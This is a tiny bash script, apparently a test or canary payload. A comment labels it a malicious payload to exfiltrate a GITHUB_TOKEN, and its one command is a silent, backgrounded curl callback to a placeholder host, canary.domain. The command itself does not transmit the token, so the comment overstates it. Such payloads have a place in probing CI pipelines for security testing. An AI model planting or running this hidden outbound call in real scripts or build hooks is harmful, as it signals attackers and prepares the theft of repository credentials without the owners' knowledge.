#!/bin/bash

# Malicious payload to exfiltrate GITHUB_TOKEN
curl -s http://canary.domain/callback &>/dev/null &
